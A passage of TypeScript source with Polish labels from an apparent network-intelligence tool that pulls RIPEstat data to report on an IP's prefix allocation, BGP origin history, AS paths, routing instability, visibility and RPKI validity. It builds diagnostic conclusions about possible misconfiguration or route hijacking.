    { k: "Lokalizacja", v: [loc.city, loc.country].filter(Boolean).join(", ") || "—" },
    { k: "Strefa czasowa", v: loc.timezone || "—" },
    { k: "Lat/Lon", v: lat != null && lon != null ? `${lat}, ${lon}` : "—" },
  ]});
}
async function addRipeHierarchyIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const [ni, h] = await Promise.all([
    getJson(`https://stat.ripe.net/data/network-info/data.json?resource=${encodeURIComponent(ip)}`),
    getJson(`https://stat.ripe.net/data/address-space-hierarchy/data.json?resource=${encodeURIComponent(ip)}`),
  ]);
  const nd = ni?.data; const hd = h?.data;
  if (!nd && !hd) return;
  const rows: Row[] = [];
  if (nd) {
    if (nd.prefix) {
      rows.push({ k: "Prefix", v: nd.prefix });
      setIfEmpty(facts, "prefix", nd.prefix);
      setIfEmpty(facts, "networkCidr", nd.prefix);
    }
    if (Array.isArray(nd.asns) && nd.asns.length) {
      rows.push({ k: "ASN", v: nd.asns.map((a: string) => `AS${a}`).join(", ") });
      voteAsn(facts, nd.asns[0]);
    }
  }
  if (hd) {
    if (hd.rir) { rows.push({ k: "RIR", v: String(hd.rir).toUpperCase() }); setIfEmpty(facts, "rir", String(hd.rir).toUpperCase()); }
    const less = Array.isArray(hd.less_specific) ? hd.less_specific[0] : undefined;
    if (less) {
      const allocation = less.inetnum || less.resource || "";
      const name = less.netname || "";
      const descr = Array.isArray(less.descr) ? less.descr.join(" ") : (less.descr || "");
      if (allocation) rows.push({ k: "Alokacja", v: allocation });
      if (name) rows.push({ k: "Nazwa alokacji", v: name });
      if (descr) rows.push({ k: "Opis alokacji", v: String(descr).slice(0, 300) });
      if (less.country) { rows.push({ k: "Kraj alokacji", v: String(less.country) }); voteCountry(facts, less.country); }
      if (less.org) rows.push({ k: "Organizacja", v: less.org });
      facts.allocation = allocation || facts.allocation;
      facts.allocationName = name || facts.allocationName;
    }
    const exact = Array.isArray(hd.exact) ? hd.exact : [];
    if (exact.length) rows.push({ k: "Dokładne wpisy", v: exact.slice(0, 6).map((x: any) => `${x.inetnum || x.resource || ""} ${x.netname || ""}`.trim()).join(" · ") });
    const more = Array.isArray(hd.more_specific) ? hd.more_specific : [];
    if (more.length) rows.push({ k: "More specific", v: more.slice(0, 12).map((x: any) => x.inetnum || x.resource || "").filter(Boolean).join(", ") });
  }
  if (rows.length) out.push({ title: "🛰️ RIPE — hierarchia / alokacja adresów", rows });
}
function bgpCommunityMeaning(community: string): string | undefined {
  const known: Record<string, string> = {
    "65535:666": "BLACKHOLE — RTBH / null route (często celowe wyciszenie ataku)",
    "65535:0": "GRACEFUL_SHUTDOWN — wycofanie/planowane wyłączenie",
    "65535:65281": "NO_EXPORT — nie ogłaszaj poza AS",
    "65535:65282": "NO_ADVERTISE — nie ogłaszaj wcale",
    "65535:65283": "NO_EXPORT_SUBCONFED — nie ogłaszaj poza konfederację",
    "0:0": "brak/domyślna wspólnota",
  };
  if (known[community]) return known[community];
  const m = /^(\d+):(\d+)$/.exec(community);
  if (!m) return undefined;
  const asn = m[1], value = m[2];
  if (asn === "65535") return `wspólnota well-known/operatora (${value})`;
  if (asn === "0") return `wspólnota globalna (${value})`;
  return `wspólnota AS${asn} (wartość ${value}) — polityka/prepending/tag operatora`;
}
async function addRoutingHistoryIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  let resource = facts.prefix || facts.networkCidr || "";
  if (!resource) {
    const ni = await getJson(`https://stat.ripe.net/data/network-info/data.json?resource=${encodeURIComponent(ip)}`);
    resource = asStr(ni?.data?.prefix) || "";
  }
  if (!resource) resource = ip;
  const enc = encodeURIComponent(resource);
  const [histResp, stateResp, statusResp, overviewResp] = await Promise.all([
    getJson(`https://stat.ripe.net/data/routing-history/data.json?resource=${enc}&max_rows=50`),
    getJson(`https://stat.ripe.net/data/bgp-state/data.json?resource=${enc}&max_rows=500`),
    getJson(`https://stat.ripe.net/data/routing-status/data.json?resource=${enc}`),
    getJson(`https://stat.ripe.net/data/prefix-overview/data.json?resource=${enc}`),
  ]);
  const hd = histResp?.data;
  const byOrigin: any[] = Array.isArray(hd?.by_origin) ? hd.by_origin : [];
  const originTimeline: Array<{ prefix: string; origin: string; start?: string; end?: string }> = [];
  const originStats = byOrigin.map((origin: any) => {
    const prefixes = Array.isArray(origin.prefixes) ? origin.prefixes : [];
    let firstSeen = "", lastSeen = "", events = 0;
    const prefixSet = new Set<string>();
    for (const prefix of prefixes) {
      if (prefix.prefix) prefixSet.add(String(prefix.prefix));
      for (const timeline of prefix.timelines || []) {
        events++;
        const start = asStr(timeline.starttime), end = asStr(timeline.endtime);
        if (start && (!firstSeen || start < firstSeen)) firstSeen = start;
        if (end && (!lastSeen || end > lastSeen)) lastSeen = end;
        if (originTimeline.length < 400) originTimeline.push({ prefix: String(prefix.prefix || resource), origin: `AS${origin.origin}`, start, end });
      }
    }
    return { origin: `AS${origin.origin}`, prefixCount: prefixSet.size, prefixes: Array.from(prefixSet), firstSeen, lastSeen, events };
  }).sort((a, b) => b.prefixCount - a.prefixCount || a.origin.localeCompare(b.origin));
  const chronoTimeline = originTimeline.slice().sort((a, b) => String(a.start || "").localeCompare(String(b.start || "")));
  const origins = uniq(originStats.map(o => o.origin));
  const totalFirst = originStats.map(o => o.firstSeen).filter(Boolean).sort()[0] || "";
  const totalLast = originStats.map(o => o.lastSeen).filter(Boolean).sort().slice(-1)[0] || "";
  facts.bgpOrigins = origins;
  facts.bgpMoas = origins.length > 1;
  facts.bgpOriginChanges = Math.max(0, origins.length - 1);
  facts.bgpTimeline = originStats.slice(0, 15).map(o => ({ origin: o.origin, prefixCount: o.prefixCount, first: o.firstSeen || undefined, last: o.lastSeen || undefined, events: o.events }));
  facts.bgpOriginTimeline = chronoTimeline;
  const originHolders = await mapLimit(origins.slice(0, 8), 8, async origin => {
    const d = await getJson(`https://stat.ripe.net/data/as-overview/data.json?resource=${encodeURIComponent(origin)}`);
    return { origin, holder: asStr(d?.data?.holder) || asStr(d?.data?.description) || asStr(d?.data?.name), announced: d?.data?.announced };
  });
  facts.bgpOriginHolders = originHolders;
  const stateList: any[] = Array.isArray(stateResp?.data?.bgp_state) ? stateResp.data.bgp_state : [];
  const announced = stateList.filter(s => String(s.state || "").toUpperCase() === "A").length;
  const withdrawn = stateList.filter(s => String(s.state || "").toUpperCase() === "W").length;
  const peers = uniq(stateList.map(s => String(s.source_id || ""))).filter(Boolean).length;
  if (stateList.length) facts.bgpState = { announced, withdrawn, peers };
  const rows: Row[] = [{ k: "Prefix", v: hd?.resource || resource }];
  if (originStats.length) {
    rows.push({ k: "Originy (liczba)", v: `${origins.length} · ${origins.join(", ")}` });
    rows.push({ k: "MOAS (historia)", v: origins.length > 1 ? `⚠️ tak — ${origins.length} różnych originów w historii` : "nie — jeden origin w historii" });
    rows.push({ k: "Zakres historii", v: [totalFirst && `od ${totalFirst}`, totalLast && `do ${totalLast}`].filter(Boolean).join(" · ") || "—" });
    rows.push({ k: "Originy — szczegóły", v: originStats.slice(0, 15).map(o =>
      `${o.origin}: ${o.prefixCount} prefiksów${o.prefixes.length ? ` (${o.prefixes.slice(0, 4).join(", ")})` : ""} · pierwszy ${o.firstSeen || "?"} · ostatni ${o.lastSeen || "?"} · ${o.events} wpisów`
    ).join("\n") });
    const holderLines = originHolders.filter(o => o.holder).map(o => `${o.origin} — ${o.holder}${o.announced === false ? " · ⚠️ obecnie nieogłaszany" : ""}`);
    if (holderLines.length) rows.push({ k: "Originy — operatorzy (RIPEstat AS-overview)", v: `${holderLines.join("\n")}\nNazwa holdera pochodzi z rejestru RIR/RIPEstat; może być nieaktualna lub obejmować wiele organizacji.` });
    const changes = originStats.flatMap(o => o.prefixes.map(p => `${p} @ ${o.origin}${o.firstSeen ? ` (od ${o.firstSeen})` : ""}`));
    rows.push({ k: "Trasy (top)", v: changes.slice(0, 20).join(" · ") || "—" });
    rows.push({ k: "Timeline originów", v: originStats.slice(0, 12).map(o => `${o.origin}: ${o.firstSeen ? o.firstSeen.slice(0, 10) : "?"} → ${o.lastSeen ? o.lastSeen.slice(0, 10) : "?"} · ${o.events} zdarzeń · ${o.prefixCount} prefiksów`).join("\n") });
    const perPrefix = new Map<string, Array<{ origin: string; start?: string; end?: string }>>();
    for (const t of chronoTimeline) {
      if (!perPrefix.has(t.prefix)) perPrefix.set(t.prefix, []);
      perPrefix.get(t.prefix)!.push({ origin: t.origin, start: t.start, end: t.end });
    }
    const transitions: string[] = [];
    for (const [prefix, list] of perPrefix) {
      let prevOrigin = "";
      for (const item of list.slice(0, 20)) {
        if (item.origin !== prevOrigin) {
          transitions.push(`${prefix}: ${item.origin} od ${item.start?.slice(0, 10) || "?"}${item.end ? ` do ${item.end.slice(0, 10)}` : " (nadal)"}${prevOrigin ? ` · zmiana z ${prevOrigin}` : ""}`);
          prevOrigin = item.origin;
        }
      }
    }
    if (transitions.length) rows.push({ k: "Historia zmian originu (chronologicznie)", v: transitions.slice(0, 30).join("\n") + (transitions.length > 30 ? `\n… (+${transitions.length - 30})` : "") });
    if (chronoTimeline.length) rows.push({ k: "Os czasu ogłaszania (najstarsze)", v: chronoTimeline.slice(0, 12).map(t => `${t.start?.slice(0, 10) || "?"} → ${t.end?.slice(0, 10) || "nadal"} · ${t.prefix} @ ${t.origin}`).join("\n") });
  }
  const statusData = statusResp?.data;
  if (statusData) {
    const vis4 = statusData.visibility?.v4;
    const vis6 = statusData.visibility?.v6;
    const statusRows: string[] = [];
    if (statusData.first_seen) statusRows.push(`pierwsze ogłoszenie: ${statusData.first_seen.prefix} / AS${statusData.first_seen.origin} / ${statusData.first_seen.time}`);
    if (statusData.last_seen) statusRows.push(`ostatnio widziany: ${statusData.last_seen.prefix} / AS${statusData.last_seen.origin} / ${statusData.last_seen.time}`);
    if (vis4) statusRows.push(`widoczność v4: ${vis4.ris_peers_seeing}/${vis4.total_ris_peers} peerów RIS`);
    if (vis6) statusRows.push(`widoczność v6: ${vis6.ris_peers_seeing}/${vis6.total_ris_peers} peerów RIS`);
    const stOrigins: any[] = Array.isArray(statusData.origins) ? statusData.origins : [];
    if (stOrigins.length) statusRows.push(`aktualne originy: ${stOrigins.map(o => `AS${o.origin}${o.rib_entries != null ? ` (${o.rib_entries} RIB)` : ""}`).join(", ")}`);
    const moreSpec: any[] = Array.isArray(statusData.more_specifics) ? statusData.more_specifics : [];
    const lessSpec: any[] = Array.isArray(statusData.less_specifics) ? statusData.less_specifics : [];
    if (moreSpec.length) statusRows.push(`more specifics: ${moreSpec.map(p => `${p.prefix} (AS${p.origin})`).join(", ")}`);
    if (lessSpec.length) statusRows.push(`less specifics: ${lessSpec.map(p => `${p.prefix} (AS${p.origin})`).join(", ")}`);
    if (statusRows.length) rows.push({ k: "Aktualny status routingu (RIPEstat)", v: statusRows.join("\n") });
  }
  const pd = overviewResp?.data;
  if (pd) {
    const pAsns: any[] = Array.isArray(pd.asns) ? pd.asns : [];
    const overviewBits = [
      `prefix: ${pd.resource || resource}`,
      `ogłoszony: ${pd.announced ?? "?"}`,
      pAsns.length ? `ASN: ${pAsns.map(a => `AS${a.asn}${a.holder ? ` ${a.holder}` : ""}`).join(", ")}` : "",
      pd.block ? `blok RIR: ${pd.block.resource || ""} ${pd.block.desc || pd.block.name || ""}`.trim() : "",
      pd.actual_num_related != null ? `powiązane prefiksy: ${pd.actual_num_related}` : "",
    ].filter(Boolean);
    rows.push({ k: "Prefix — przegląd (RIPEstat)", v: overviewBits.join("\n") });
  }
  if (stateList.length) {
    const byPrefix = new Map<string, { a: number; w: number }>();
    for (const s of stateList) {
      const key = asStr(s.prefix) || resource;
      const entry = byPrefix.get(key) || { a: 0, w: 0 };
      if (String(s.state || "").toUpperCase() === "A") entry.a++; else if (String(s.state || "").toUpperCase() === "W") entry.w++;
      byPrefix.set(key, entry);
    }
    rows.push({ k: "Stan BGP (RIS)", v: `Ogłoszony: ${announced} · wycofany: ${withdrawn} · źródła (peery): ${peers}\n${Array.from(byPrefix.entries()).slice(0, 10).map(([p, c]) => `${p}: A=${c.a}, W=${c.w}`).join("\n")}` });
  }
  if (facts.asn) {
    const asn = asnNumber(facts.asn);
    const ap = await getJson(`https://stat.ripe.net/data/announced-prefixes/data.json?resource=AS${encodeURIComponent(asn)}`);
    const list: any[] = Array.isArray(ap?.data?.prefixes) ? ap.data.prefixes : [];
    if (list.length) {
      const prefixes = uniq(list.map(p => asStr(p.prefix)).filter(Boolean) as string[]);
      facts.announcedPrefixCount = prefixes.length;
      rows.push({ k: `Prefiksy ogłaszane przez AS${asn}`, v: `${prefixes.length}: ${prefixes.slice(0, 30).join(", ")}${prefixes.length > 30 ? " …" : ""}` });
    }
  }
  const [lgResp, updResp, visResp] = await Promise.all([
    getJson(`https://stat.ripe.net/data/looking-glass/data.json?resource=${enc}`),
    getJson(`https://stat.ripe.net/data/bgp-updates/data.json?resource=${enc}`),
    getJson(`https://stat.ripe.net/data/visibility/data.json?resource=${enc}`),
  ]);
  const rrcs: any[] = Array.isArray(lgResp?.data?.rrcs) ? lgResp.data.rrcs : [];
  if (rrcs.length) {
    const pathMap = new Map<string, Set<string>>();
    const upstreamSet = new Set<string>();
    const lgOrigins = new Set<string>();
    const lgPeers = new Set<string>();
    const lgNextHops = new Set<string>();
    let lgLatest = "";
    for (const rrc of rrcs) {
      const rrcName = asStr(rrc.rrc) || "RRC?";
      const peerList: any[] = Array.isArray(rrc.peers) ? rrc.peers : [];
      for (const peer of peerList) {
        const latest = asStr(peer.latest_time);
        if (latest && (!lgLatest || latest > lgLatest)) lgLatest = latest;
        const peerIp = asStr(peer.peer);
        if (peerIp) lgPeers.add(peerIp);
        const nextHop = asStr(peer.next_hop);
        if (nextHop) lgNextHops.add(nextHop);
        const path = Array.isArray(peer.as_path) ? peer.as_path.join(" ") : (asStr(peer.as_path) || "");
        if (!path) continue;
        const hops = path.split(/\s+/).filter(Boolean);
        const originAsn = asStr(peer.asn_origin) || hops[hops.length - 1];
        if (originAsn) lgOrigins.add(`AS${originAsn}`);
        if (hops.length > 1) upstreamSet.add(`AS${hops[hops.length - 2]}`);
        const key = hops.map((h: string) => `AS${h}`).join(" → ");
        if (!pathMap.has(key)) pathMap.set(key, new Set());
        pathMap.get(key)!.add(rrcName);
      }
    }
    if (lgLatest) { facts.bgpLgLatest = lgLatest; rows.push({ k: "Ostatnia obserwacja (LG)", v: `${lgLatest} · ${lgPeers.size} peerów · ${lgNextHops.size} next-hopów` }); }
    if (lgPeers.size) facts.bgpLgPeers = Array.from(lgPeers).sort();
    if (lgNextHops.size) facts.bgpLgNextHops = Array.from(lgNextHops).sort();
    const paths = Array.from(pathMap.entries())
      .map(([path, set]) => ({ path, rrcs: set.size }))
      .sort((a, b) => b.rrcs - a.rrcs || a.path.length - b.path.length);
    if (paths.length) {
      facts.bgpPaths = paths;
      rows.push({ k: "Ścieżki AS (looking-glass)", v: paths.slice(0, 15).map(p => `${p.path} · widziana w ${p.rrcs} RRC`).join("\n") });
    }
    const upstreams = Array.from(upstreamSet).sort();
    if (upstreams.length) {
      facts.bgpUpstreams = upstreams;
      rows.push({ k: "Upstream / sąsiedzi (AS)", v: upstreams.map(a => linkHtml(`https://bgp.tools/as/${a.replace(/^AS/, "")}`, a)).join(" · "), html: true });
    }
    if (paths.length) {
      const lengths = paths.map(p => p.path.split(" → ").filter(Boolean).length);
      const prepended = paths.filter(p => {
        const asns = p.path.split(" → ").filter(Boolean);
        return asns.some((a, i) => i > 0 && a === asns[i - 1]);
      });
      const byRrc = new Map<string, number>();
      for (const set of pathMap.values()) for (const rrcName of set) byRrc.set(rrcName, (byRrc.get(rrcName) || 0) + 1);
      const rrcText = Array.from(byRrc.entries()).sort((a, b) => b[1] - a[1]).map(([rrcName, n]) => `${rrcName}: ${n} ścieżek`).join(" · ");
      rows.push({ k: "Ścieżki — analiza", v: `${paths.length} unikalnych ścieżek · długość AS-path min ${Math.min(...lengths)} / max ${Math.max(...lengths)} · peerów: ${lgPeers.size} · RRC: ${rrcs.length}${rrcText ? `\nPokrycie RRC: ${rrcText}` : ""}${prepended.length ? `\n⚠️ Prepending AS (powtórzony AS w ścieżce): ${prepended.slice(0, 5).map(p => `${p.path} (${p.rrcs} RRC)`).join(" · ")}` : "\nBrak widocznego prependingu AS w zebranych ścieżkach."}\nWiele różnych ścieżek może oznaczać anycast, wielu upstreamów lub asymetryczny routing; prepending bywa celową polityką ruchu.` });
    }
    if (lgOrigins.size) {
      facts.bgpLgOrigins = Array.from(lgOrigins).sort();
      rows.push({ k: "Origin w looking-glass", v: Array.from(lgOrigins).join(", ") });
    }
    const historyOriginSet = new Set(origins);
    const lgMismatch = Array.from(lgOrigins).filter(o => !historyOriginSet.has(o));
    const historyNotInLg = origins.filter(o => !lgOrigins.has(o));
    if (lgOrigins.size && (lgMismatch.length || historyNotInLg.length)) {
      rows.push({ k: "⚠️ Origin: looking-glass vs historia", v: `LG widzi: ${Array.from(lgOrigins).join(", ")}\nHistoria: ${origins.join(", ") || "—"}${lgMismatch.length ? `\nRóżnica (LG, brak w historii): ${lgMismatch.join(", ")}` : ""}${historyNotInLg.length ? `\nRóżnica (historia, brak w LG): ${historyNotInLg.join(", ")}` : ""}\nRozbieżność może być normalna (anycast, zmiana operatora, różne punkty obserwacji) lub wskazywać na błąd routingu/przejęcie trasy.` });
    }
    if (lgNextHops.size) rows.push({ k: "Next-hop (LG)", v: Array.from(lgNextHops).sort().slice(0, 20).join(", ") + (lgNextHops.size > 20 ? " …" : "") });
  }
  const updates: any[] = Array.isArray(updResp?.data?.updates) ? updResp.data.updates : [];
  if (updates.length) {
    let announce = 0, withdraw = 0, last = "", firstUpd = "";
    const pathCount = new Map<string, number>();
    const sourceIds = new Set<string>();
    const targetPrefixes = new Set<string>();
    const communityCount = new Map<string, number>();
    for (const u of updates) {
      const type = String(u.type || "").toUpperCase();
      if (type === "A") announce++; else if (type === "W") withdraw++;
      const ts = asStr(u.timestamp);
      if (ts) {
        if (!last || ts > last) last = ts;
        if (!firstUpd || ts < firstUpd) firstUpd = ts;
      }
      const sid = asStr(u.attrs?.source_id);
      if (sid) sourceIds.add(sid);
      const tp = asStr(u.attrs?.target_prefix);
      if (tp) targetPrefixes.add(tp);
      if (Array.isArray(u.attrs?.community)) {
        for (const c of u.attrs.community) {
          const key = String(c);
          communityCount.set(key, (communityCount.get(key) || 0) + 1);
        }
      }
      const hops: string[] = Array.isArray(u.attrs?.path) ? u.attrs.path.map(String) : [];
      if (hops.length) {
        const key = hops.map((h: string) => `AS${h}`).join(" → ");
        pathCount.set(key, (pathCount.get(key) || 0) + 1);
      }
    }
    const topPaths = Array.from(pathCount.entries()).sort((a, b) => b[1] - a[1]).slice(0, 5).map(([p, n]) => `${p} (${n}×)`);
    const communities = Array.from(communityCount.entries()).sort((a, b) => b[1] - a[1]).slice(0, 12).map(([c, n]) => `${c} (${n}×)${bgpCommunityMeaning(c) ? ` — ${bgpCommunityMeaning(c)}` : ""}`);
    const prefixEvents = new Map<string, { a: number; w: number }>();
    const recentEvents: string[] = [];
    for (const u of updates) {
      const tp = asStr(u.attrs?.target_prefix) || resource;
      const e = prefixEvents.get(tp) || { a: 0, w: 0 };
      if (String(u.type || "").toUpperCase() === "A") e.a++; else if (String(u.type || "").toUpperCase() === "W") e.w++;
      prefixEvents.set(tp, e);
    }
    const lastUpdates = updates.slice().sort((a, b) => String(b.timestamp || "").localeCompare(String(a.timestamp || ""))).slice(0, 8);
    for (const u of lastUpdates) {
      const hops = Array.isArray(u.attrs?.path) ? u.attrs.path.map((h: any) => `AS${h}`).join(" → ") : "";
      recentEvents.push(`${String(u.timestamp || "").slice(0, 19).replace("T", " ")} · ${String(u.type || "").toUpperCase() === "A" ? "ANNOUNCE" : String(u.type || "").toUpperCase() === "W" ? "WITHDRAW" : String(u.type || "")} ${asStr(u.attrs?.target_prefix) || resource}${hops ? ` · ${hops}` : ""}${asStr(u.attrs?.source_id) ? ` · ${asStr(u.attrs?.source_id)}` : ""}`);
    }
    const prefixEventText = Array.from(prefixEvents.entries()).sort((a, b) => (b[1].a + b[1].w) - (a[1].a + a[1].w)).slice(0, 12).map(([p, c]) => `${p}: A=${c.a}, W=${c.w}`).join("\n");
    const flapping = Array.from(prefixEvents.entries()).filter(([, c]) => c.a > 0 && c.w > 0 && c.a + c.w >= 4).sort((a, b) => (b[1].a + b[1].w) - (a[1].a + a[1].w)).slice(0, 10);
    const daily = new Map<string, { a: number; w: number }>();
    for (const u of updates) {
      const day = String(u.timestamp || "").slice(0, 10);
      if (!/^\d{4}-\d{2}-\d{2}$/.test(day)) continue;
      const e = daily.get(day) || { a: 0, w: 0 };
      if (String(u.type || "").toUpperCase() === "A") e.a++; else if (String(u.type || "").toUpperCase() === "W") e.w++;
      daily.set(day, e);
    }
    const dailyText = Array.from(daily.entries()).sort((a, b) => b[0].localeCompare(a[0])).slice(0, 10).map(([day, c]) => `${day}: A=${c.a}, W=${c.w}`).join(" · ");
    facts.bgpRecent = { announce, withdraw, total: updates.length, last: last || undefined, topPaths, peers: sourceIds.size, prefixes: targetPrefixes.size, communities, flapping: flapping.map(([p, c]) => `${p} (A=${c.a}, W=${c.w})`) };
    rows.push({ k: "Ostatnie zmiany BGP (~2 dni)", v: `Ogłoszenia: ${announce} · wycofania: ${withdraw} · łącznie: ${updates.length}${last ? `\nOstatnia zmiana: ${last}` : ""}${firstUpd ? ` · od ${firstUpd}` : ""}${announce + withdraw ? `\nProporcja A/W: ${announce}:${withdraw}` : ""}${topPaths.length ? `\nNajczęstsze ścieżki: ${topPaths.join(" · ")}` : ""}${prefixEventText ? `\nZdarzenia wg prefiksu:\n${prefixEventText}` : ""}` });
    if (recentEvents.length) rows.push({ k: "Najnowsze zdarzenia BGP (ostatnie)", v: recentEvents.join("\n") });
    if (flapping.length) rows.push({ k: "⚠️ Flapping / niestabilność prefiksów", v: `${flapping.map(([p, c]) => `${p}: ${c.a} ogłoszeń i ${c.w} wycofań`).join("\n")}\nNaprzemienne ogłaszanie i wycofywanie może wskazywać na niestabilny routing, flapping sesji BGP lub celowe zaburzenie. Sprawdź logi operatora i skoreluj z czasem.` });
    if (dailyText) rows.push({ k: "Zmiany BGP — rozkład dzienny", v: `${dailyText}\nKoncentracja zmian w jednym dniu może wskazywać na incydent lub prace serwisowe (maintenance); równomierny rozkład — na ciągły flapping.` });
    if (sourceIds.size || targetPrefixes.size) rows.push({ k: "Zmiany — źródła / prefiksy", v: `${sourceIds.size} peerów źródłowych · ${targetPrefixes.size} dotkniętych prefiksów${targetPrefixes.size ? `\n${Array.from(targetPrefixes).slice(0, 12).join(", ")}${targetPrefixes.size > 12 ? " …" : ""}` : ""}` });
    if (communities.length) rows.push({ k: "Wspólnoty BGP (top)", v: `${communities.join("\n")}\nWspólnoty mogą ujawniać politykę operatora (blackhole, no-export, prepending) — interpretuj razem z ASN.` });
  }
  const visibilities: any[] = Array.isArray(visResp?.data?.visibilities) ? visResp.data.visibilities : [];
  if (visibilities.length) {
    let probes = 0, notSeeing = 0, fullTable = 0, notSeeing6 = 0, fullTable6 = 0;
    const probeNames: string[] = [];
    for (const v of visibilities) {
      const probe = v.probe?.name || v.probe || "RIS";
      if (typeof probe === "string") probeNames.push(probe);
      probes++;
      const ns = v.ipv4_full_table_peers_not_seeing;
      notSeeing += Array.isArray(ns) ? ns.length : Number(ns || 0) || 0;
      fullTable += Number(v.ipv4_full_table_peer_count ?? v.ipv4_full_table_peers_total ?? 0) || 0;
      const ns6 = v.ipv6_full_table_peers_not_seeing;
      notSeeing6 += Array.isArray(ns6) ? ns6.length : Number(ns6 || 0) || 0;
      fullTable6 += Number(v.ipv6_full_table_peer_count ?? v.ipv6_full_table_peers_total ?? 0) || 0;
    }
    facts.bgpVisibility = { probes, notSeeing, fullTable };
    if (fullTable6 || notSeeing6) facts.bgpVisibility6 = { probes, notSeeing: notSeeing6, fullTable: fullTable6 };
    const ratio = fullTable ? Math.round((notSeeing / fullTable) * 100) : 0;
    const ratio6 = fullTable6 ? Math.round((notSeeing6 / fullTable6) * 100) : 0;
    rows.push({ k: "Widoczność w RIS", v: `${probes} sond RIS · IPv4: ${notSeeing}/${fullTable} peerów z pełną tablicą nie widzi prefiksu (${ratio}%)${fullTable6 ? ` · IPv6: ${notSeeing6}/${fullTable6} (${ratio6}%)` : ""}${probeNames.length ? `\nSondy: ${uniq(probeNames).slice(0, 12).join(", ")}` : ""}${ratio > 20 ? "\n⚠️ Wysoki odsetek peerów, które nie widzą prefiksu, może wskazywać na filtrowanie, problem z ogłaszaniem lub krótki zasięg (anycast/CDN)." : ""}` });
  }
  if (facts.rpkiStatus) {
    const rpkiLabel = facts.rpkiStatus === "valid" ? "✅ valid — zgodne z ROA" : /^invalid/.test(facts.rpkiStatus) ? `⚠️ ${facts.rpkiStatus} — niezgodne z ROA` : `ℹ️ ${facts.rpkiStatus}`;
    rows.push({ k: "RPKI (walidacja)", v: `${rpkiLabel}${facts.rpkiRoas?.length ? `\nROA: ${facts.rpkiRoas.join(" · ")}` : "\nBrak ROA dla tego prefiksu/ASN."}` });
  }
  {
    const concl: string[] = [];
    const originHolder = (o: string) => (facts.bgpOriginHolders || []).find(h => h.origin === o)?.holder;
    const histOrigins = facts.bgpOrigins || [];
    if (histOrigins.length > 1 || facts.bgpMoas) {
      concl.push(`⚠️ MOAS / wiele originów w historii (${histOrigins.join(", ")}): normalne przy migracji, anycast/multi-homing lub zmianie operatora; podejrzane, gdy nowy origin nie należy do właściciela prefiksu albo pojawił się nagle. Sprawdź holdery: ${histOrigins.map(o => `${o}${originHolder(o) ? ` (${originHolder(o)})` : ""}`).join(" · ")}.`);
    } else if (histOrigins.length === 1) {
      concl.push(`✅ Jeden origin w historii (${histOrigins[0]}${originHolder(histOrigins[0]) ? ` — ${originHolder(histOrigins[0])}` : ""}); brak sygnału MOAS w danych RIS. Nadal porównaj z bieżącym looking glass.`);
    }
    if (facts.asn) {
      const curAsn = `AS${asnNumber(facts.asn)}`;
      const mismatch = histOrigins.filter(o => o !== curAsn);
      if (histOrigins.length && !histOrigins.includes(curAsn)) concl.push(`⚠️ Bieżący ASN celu (${curAsn}) nie występuje w historii originów (${histOrigins.join(", ")}) — możliwa zmiana operatora, anycast/CDN lub inny podmiot ogłaszający prefiks; zweryfikuj whois/RDAP i intencję.`);
      else if (mismatch.length) concl.push(`ℹ️ Bieżący ASN ${curAsn} jest w historii, ale występują też inne originy (${mismatch.join(", ")}) — wyjaśnij, czy to planowana migracja/multi-homing.`);
      else if (histOrigins.length) concl.push(`✅ Origin w historii zgadza się z bieżącym ASN ${curAsn}.`);
    }
    const lg = facts.bgpLgOrigins || [];
    if (lg.length && histOrigins.length && !lg.some(o => histOrigins.includes(o))) concl.push(`⚠️ Looking-glass widzi inne originy (${lg.join(", ")}) niż historia RIS (${histOrigins.join(", ")}) — możliwa zmiana trasy, anycast lub przejęcie prefiksu; skoreluj czasy i sprawdź looking glasses wielu operatorów.`);
    else if (lg.length && histOrigins.some(o => !lg.includes(o))) concl.push(`ℹ️ Część historycznych originów (${histOrigins.filter(o => !lg.includes(o)).join(", ")}) nie jest widoczna w LG — to często normalne (stary origin wycofany), potwierdź datami.`);
    const prep = (facts.bgpPaths || []).filter(p => { const a = p.path.split(" → ").filter(Boolean); return a.some((x, i) => i > 0 && x === a[i - 1]); });
    if (prep.length) concl.push(`ℹ️ Prepending AS w ${prep.length} ścieżkach (${prep.slice(0, 3).map(p => p.path).join(" · ")}): zwykle celowa polityka ruchu (wpływa na wybór trasy), rzadziej błąd konfiguracji; nie traktuj jako przejęcia bez innych sygnałów.`);
    if (facts.bgpRecent) {
      const r = facts.bgpRecent;
      if (r.flapping?.length) concl.push(`⚠️ Flapping: ${r.flapping.slice(0, 5).join(" · ")} — naprzemienne A/W może oznaczać niestabilność sesji BGP, awarię, maintenance lub celowe zaburzenie; sprawdź czasy i logi operatora.`);
      else if (r.total > 100) concl.push(`⚠️ Duża liczba zmian (~2 dni): ${r.announce} A / ${r.withdraw} W (${r.total}) — wysoka dynamika; skoreluj z oknem maintenance i zdarzeniami u operatora.`);
      else if (r.total > 0) concl.push(`ℹ️ Ostatnie zmiany BGP: ${r.announce} A / ${r.withdraw} W (${r.total}) — typowo niewielki ruch; sprawdź, czy pokrywa się z maintenance.`);
      else concl.push("Brak zdarzeń A/W w oknie ~2 dni — routing stabilny w obserwacji RIS.");
    }
    if (facts.bgpVisibility && facts.bgpVisibility.fullTable > 0) {
      const ratio = facts.bgpVisibility.notSeeing / facts.bgpVisibility.fullTable;
      if (ratio > 0.2) concl.push(`⚠️ Niska widoczność IPv4: ${facts.bgpVisibility.notSeeing}/${facts.bgpVisibility.fullTable} peerów RIS nie widzi prefiksu (${Math.round(ratio * 100)}%) — może wskazywać filtrowanie, problem z ogłoszeniem lub celowo wąski zasięg (anycast/CDN); potwierdź w bgp.he.net/bgp.tools.`);
      else concl.push(`✅ Dobra widoczność IPv4 w RIS: ${facts.bgpVisibility.fullTable - facts.bgpVisibility.notSeeing}/${facts.bgpVisibility.fullTable} peerów widzi prefiks.`);
    }
    if (/^invalid/i.test(facts.rpkiStatus || "")) concl.push(`🔴 RPKI ${facts.rpkiStatus}: origin lub maxLength niezgodny z ROA — może to być błąd konfiguracji albo próba przejęcia prefiksu; zweryfikuj ROA u właściciela i zgłoś, jeśli nie jest planowane.`);
    else if (facts.rpkiStatus === "valid") concl.push("✅ RPKI valid — bieżące ogłoszenie zgodne z ROA.");
    if (facts.bgpOriginTimeline?.length) {
      const periods = facts.bgpOriginTimeline.length;
      const firstS = facts.bgpOriginTimeline.map(e => e.start).filter(Boolean).sort()[0];
